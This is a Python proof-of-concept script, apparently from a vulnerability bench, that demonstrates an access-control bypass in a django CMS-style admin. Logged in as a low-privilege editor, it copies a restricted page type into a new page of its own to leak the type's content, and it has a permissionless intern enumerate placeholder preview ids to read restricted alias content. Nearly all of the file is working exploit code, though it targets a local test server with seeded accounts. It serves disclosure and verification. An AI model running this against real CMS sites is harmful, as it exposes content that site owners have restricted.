"""Proof: a staff user who may not view a page type copies its content into a page of his own.
usage: python3 -I proof.py http://127.0.0.1:8000
Uses the accounts and pages the bench seed creates (editor, director-only page type "Board template")."""
import http.cookiejar, re, secrets, sys, urllib.error, urllib.parse, urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8000').rstrip('/')
PW = 'Local-test-only-0001!'


class Session:
    def __init__(self, user):
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar), NoRedirect())
        page = self.get('/en/admin/login/')[1]
        st, _, loc = self.post('/en/admin/login/', {'username': user, 'password': PW,
                                                     'csrfmiddlewaretoken': csrf(page), 'next': '/en/admin/'})
        if st != 302:
            raise SystemExit(f'login failed for {user}: {st}')

    def req(self, path, data=None):
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        r = urllib.request.Request(BASE + path, data=body, headers={'Referer': BASE + '/en/admin/'})
        try:
            with self.op.open(r, timeout=60) as resp:
                return resp.status, resp.read().decode('utf-8', 'replace'), resp.headers.get('Location')
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace'), e.headers.get('Location')

    def get(self, path):
        return self.req(path)

    def post(self, path, data):
        return self.req(path, data)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def csrf(html):
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', html).group(1)


def find_pagecontent(admin, title):
    """Return (content_type_id, pagecontent_id) of the PageContent with the given <title>."""
    for ct in range(1, 80):
        st, body, _ = admin.get(f'/en/admin/cms/placeholder/object/{ct}/preview/1/')
        if st == 200 and '<title>' in body:
            for pk in range(1, 60):
                st, body, _ = admin.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{pk}/')
                if st == 200 and f'<title>{title}' in body:
                    return ct, pk
            break
    raise SystemExit(f'could not find page content {title!r}')


def main():
    admin, editor = Session('siteadmin'), Session('editor')   # siteadmin only to look up ids / reference text

    # ids: page type "Board template" (page id from the add-page form), parent "Editor area"
    st, form, _ = admin.get('/en/admin/cms/pagecontent/add/')
    tmpl_page_id = re.search(r'<option value="(\d+)">Board template', form).group(1)
    ct, tmpl_pc = find_pagecontent(admin, 'Board template')
    _, area_pc = find_pagecontent(admin, 'Editor area')
    st, body, _ = admin.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{tmpl_pc}/')
    secret = re.search(r'RESTRICTED-TEMPLATE [^<\s]+', body).group(0)
    # Editor area's page id, from the toolbar of its preview ("page_id": "N")
    st, body, _ = admin.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{area_pc}/')
    area_page_id = re.search(r'"page_id": "(\d+)"', body).group(1)
    print(f'[info] page type id={tmpl_page_id}, pagecontent={tmpl_pc}, editor area page={area_page_id}, secret={secret!r}')

    # CONTROL: the editor is denied the restricted page type through the normal ways in
    ok_control = True
    for ep in ('preview', 'edit', 'structure'):
        st, body, _ = editor.get(f'/en/admin/cms/placeholder/object/{ct}/{ep}/{tmpl_pc}/')
        print(f'[control] editor {ep} of Board template -> HTTP {st}, secret shown: {secret in body}')
        ok_control &= (secret not in body and st in (302, 403, 404))
    st, body, _ = editor.get(f'/en/admin/cms/pagecontent/{tmpl_pc}/change/')
    print(f'[control] editor admin change view of Board template -> HTTP {st}, secret shown: {secret in body}')
    ok_control &= secret not in body
    if not ok_control:
        print('control failed: editor can already see the page type'); sys.exit(1)

    # GAP: add a sub page of "Editor area" with source=<restricted page type>
    slug = 'leak-' + secrets.token_hex(4)
    path = f'/en/admin/cms/pagecontent/add/?parent_page={area_page_id}'
    st, form, _ = editor.get(path)
    st, body, loc = editor.post(path, {'csrfmiddlewaretoken': csrf(form), 'source': tmpl_page_id, 'title': slug,
                                       'slug': slug, 'parent_page': area_page_id, '_save': 'Save'})
    print(f'[gap] editor POST add page from source={tmpl_page_id} -> HTTP {st} {loc}')
    st, body, _ = editor.get(f'/en/editor-area/{slug}/')
    leaked = secret in body
    print(f'[gap] editor GET /en/editor-area/{slug}/ -> HTTP {st}, secret shown: {leaked}')

    # second, independent observation: intern (no permissions at all) reads the alias content
    intern = Session('intern')
    st_admin = intern.get('/en/admin/djangocms_alias/alias/')[0]
    alias_leak = False
    for act in range(1, 80):
        st, body, _ = intern.get(f'/en/admin/cms/placeholder/object/{act}/preview/1/')
        if 'RESTRICTED-ALIAS' in body:
            alias_leak = True
            print(f'[gap2] intern: alias admin -> HTTP {st_admin}; /admin/cms/placeholder/object/{act}/preview/1/ shows '
                  + re.search(r'RESTRICTED-ALIAS [^<\s]+', body).group(0))
            break
    if not alias_leak:
        print('[gap2] alias content not readable by intern (not part of the main proof)')

    if leaked:
        print('PROOF: OK'); sys.exit(0)
    print('gap not shown'); sys.exit(1)


if __name__ == '__main__':
    main()
